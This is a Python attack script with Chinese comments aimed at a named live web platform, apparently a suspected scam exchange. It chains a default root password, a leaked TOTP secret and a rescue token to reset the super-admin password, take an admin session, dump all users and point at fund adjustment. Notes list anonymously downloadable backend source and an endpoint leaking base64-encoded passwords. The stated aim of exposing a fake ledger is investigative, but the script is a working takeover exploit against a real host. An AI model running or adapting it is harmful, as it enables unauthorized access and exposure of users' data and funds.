```python
import requests, pyotp
B="http://zirstmall.cc:3001"; s=requests.Session()
# 1) root 控制台默认口令，直接回显 root 明文 TOTP 密钥
sec=s.post(B+"/api/admin/root/gate/verify-login",json={"password":"870628"}).json()["totpSecretB32"]
# 2) 算 TOTP 换救援令牌
tok=s.post(B+"/api/admin/root/open-rescue-session",
    json={"password":"870628","totpCode":pyotp.TOTP(sec).now()}).json()["rescueToken"]
# 3) 救援令牌重置 super(admin) 口令
s.post(B+"/api/admin/root/reset-staff-password",
    json={"rescueToken":tok,"login":"admin","newPassword":"YourStrong!2026"})
# 4) 用新口令登录，回显 admin TOTP 密钥
sec2=s.post(B+"/api/admin/gate/verify-login",
    json={"login":"admin","password":"YourStrong!2026"}).json()["totpSecretB32"]
# 5) 算码下发 super 会话 Cookie(heyue_admin_sid)
s.post(B+"/api/admin/totp/verify",
    json={"login":"admin","code":pyotp.TOTP(sec2).now(),"issueAdminSession":True})
assert s.get(B+"/api/admin/gate/session").json()["staff"]["role"]=="super"
# 6) 任意用户调账 / 导出全量用户(不动存量)
users=s.get(B+"/api/admin/users").json()["records"]
# s.post(B+"/api/admin/finance/fund-adjust",json={"userId":UID,"direction":"add","amount":1})
# ---- 一票否决判真伪：对无效地址提现，approve 后是否置「已完成」且无 txid ----
u=requests.Session(); u.post(B+"/api/auth/login",json={"email":OWN_EMAIL,"password":OWN_PWD})
rec=u.post(B+"/api/finance/withdraw/submit",json={"amount":1,
    "toAddress":"TXinvalid1111111111111111111111111111","network":"TRC20/TRON",
    "withdrawPassword":OWN_WDPWD}).json()["record"]["id"]
s.post(B+"/api/admin/finance/withdraw/review",json={"id":rec,"action":"approve"})
# 回读 status=="已完成" 且无 txid ⇒ 记账盘，资金不可真实落袋
```

判据补充：
- 出账侧：/api/admin/finance/withdraw 记录里 toAddress 大量为 "123456"/"Jfjfhdhdidjdjdjdfj"/"—" 等无效串却状态=已完成 ⇒ 零真实打款。
- 收金侧：用 TronGrid 查 /api/admin/finance/recharge 里的收款地址，若有真实 TRX/USDT 余额与转账 ⇒ 平台真实收金（单向资金黑洞盘）。
- 全量后端源码匿名可取：GET /server/index.js、admin-records-api.js、recharge-chain-watch.js、totp-server.js。
- 敏感接口 /api/finance/withdraw/mine 回传会员 passwordHash/withdrawPasswordHash = base64(明文)。